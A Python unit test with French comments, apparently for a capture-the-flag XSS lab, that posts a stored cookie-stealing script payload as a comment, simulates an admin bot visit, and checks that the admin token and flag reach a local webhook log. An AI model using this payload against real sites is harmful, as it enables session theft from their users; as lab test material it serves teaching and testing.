import sys
import os
import time

sys.path.insert(0, os.path.dirname(__file__))

import app

client = app.app.test_client()

# 1. Verification liste des commentaires
r_comms = client.get('/api/comments').get_json()
assert len(r_comms) >= 3, f"Expected at least 3 initial comments, got {len(r_comms)}"

# 2. Vidage prealable des logs webhook
client.post('/api/webhook/clear')

# 3. Injection d'un payload XSS de vol de cookie ciblant le webhook local
payload_xss = "<script>fetch('/api/webhook?cookie=' + document.cookie)</script>"
r_post = client.post('/api/comments', json={
    'author': 'Hacker Student',
    'content': payload_xss
}).get_json()

assert r_post.get('success') is True, f"Comment submission failed: {r_post}"
comment_id = r_post.get('id')

# Simule la visite du bot directement pour le test unitaire
app.bot_visit_comment(comment_id)

# 4. Verification de la reception du cookie admin exfiltre dans les logs webhook
time.sleep(0.5)
logs = client.get('/api/webhook/logs').get_json()
assert len(logs) > 0, "Webhook logs should contain at least 1 exfiltrated request"

found_flag = False
for log in logs:
    query = log.get('query_params', '')
    if 'ADMIN_TOKEN' in query and 'CTF{' in query:
        found_flag = True
        print(f"SUCCESS: Cookie exfiltrated successfully into webhook log: {query}")
        break

assert found_flag, f"Flag was not found in webhook logs: {logs}"
print("SUCCESS: XSS Stored unit test verified perfectly!")
